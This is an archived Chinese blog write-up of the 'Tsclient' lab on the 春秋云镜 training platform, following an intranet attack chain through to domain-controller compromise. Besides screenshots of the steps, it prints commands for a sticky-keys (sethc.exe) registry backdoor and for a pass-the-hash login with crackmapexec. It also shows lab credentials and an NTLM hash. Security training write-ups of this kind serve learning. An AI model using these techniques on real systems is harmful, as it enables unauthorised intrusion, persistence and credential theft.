---
title: 春秋云镜-Tsclient
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/07/13/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Tsclient
published_at: '2024-07-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 感觉已经国赛已经寄了 四川旅游计划 启动 春秋云镜-Tsclient外网先扫描端口 尝试爆破mssql的账号密码 得到密码为1qaz!QAZ 成功登录mssql 激活xpcmdshell 成功执行命令 msf生成shell 反弹到自己的vps上面来
  使用msf自动提权 得到第一个flag 搭建隧道 把流量传出来 扫描内...
license: 版权归原作者所有
content_hash: sha256:48a5de7a6051cf2facc2a8f6a8a711a591ceabd36457045e137767e0fcb1004e
---

> **原文标题**：春秋云镜-Tsclient
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/07/13/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Tsclient>
> **发布日期**：2024-07-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 感觉已经国赛已经寄了 四川旅游计划 启动

## 外网

先扫描端口

![image-20240713131250829](./images/01.webp)

尝试爆破mssql的账号密码

![image-20240713133854277](./images/02.webp)

得到密码为1qaz!QAZ 成功登录mssql

![image-20240713133941858](./images/03.webp)

激活xpcmdshell 成功执行命令

![image-20240713134223425](./images/04.webp)

msf生成shell 反弹到自己的vps上面来

![image-20240713141040753](./images/05.webp)

使用msf自动提权

![image-20240713141115590](./images/06.webp)

得到第一个flag

![image-20240713141319513](./images/07.webp)

搭建隧道 把流量传出来

![image-20240713143723608](./images/08.webp)

![image-20240713143715181](./images/09.webp)

扫描内网

```
[*] 172.22.8.31          XIAORANG\WIN19-CLIENT
[*] 172.22.8.15    [+]DC XIAORANG\DC01
[*] WebTitle:http://172.22.8.18        code:200 len:703    title:IIS Windows Server
NetInfo:
[*]172.22.8.18
   [->]WIN-WEB
   [->]172.22.8.18
   [->]2001:0:348b:fb58:3c9d:2e4a:d89d:b62b
NetInfo:
[*]172.22.8.46
   [->]WIN2016
   [->]172.22.8.46
NetInfo:
[*]172.22.8.31
   [->]WIN19-CLIENT
   [->]172.22.8.31
NetInfo:
[*]172.22.8.15
   [->]DC01
   [->]172.22.8.15
[*] 172.22.8.46          XIAORANG\WIN2016           Windows Server 2016 Datacenter 14393
[*] WebTitle:http://172.22.8.46        code:200 len:703    title:IIS Windows Server
[+] mssql:172.22.8.18:1433:sa 1qaz!QAZ
```

172.22.8.18 是当前主机 存在dc和WIN2016

执行net user

![image-20240713144725618](./images/10.webp)

发现存在一个john用户

使用hashdump 取出用户的hash

![image-20240713144808640](./images/11.webp)

没啥思路 看看wp

得知需要模拟 John 用户的令牌, 并访问 `\\tsclient`共享 (172.22.8.31

使用msf获取用户令牌

先使用提权到system的用户 再弹一次shell

然后使用incognito 劫持令牌

![image-20240713153804140](./images/12.webp)

获取劫持到的john令牌 登入

![image-20240713153850980](./images/13.webp)

可以查看挂载了那些盘

![image-20240713153932094](./images/14.webp)

读取credential.txt

![image-20240713154008090](./images/15.webp)

## 172.22.8.46

密码喷洒 寻找账号密码

![image-20240713154335244](./images/16.webp)

尝试登录

![image-20240713154847198](./images/17.webp)

使用linux试试看

```
proxychains rdesktop 172.22.8.46 -u Aldrich -d xiaorang.lab -p 'test@123'  -r disk:LinuxPictures=/home/kali/桌面/rdp
```

成功登录46 绑定注册表

```
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe"
```

提权

![image-20240713160401776](./images/18.webp)

得到flag2

利用mimikatz读取hash

![image-20240713162852379](./images/19.webp)

## 172.22.8.15

hash 传递登录域控获取flag

```
proxychains crackmapexec smb 172.22.8.15 -U Administrator -H c9d81bdcf3ec8b1def10328a7cc2f08 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

成功获取flag3

![image-20240713164418074](./images/20.webp)
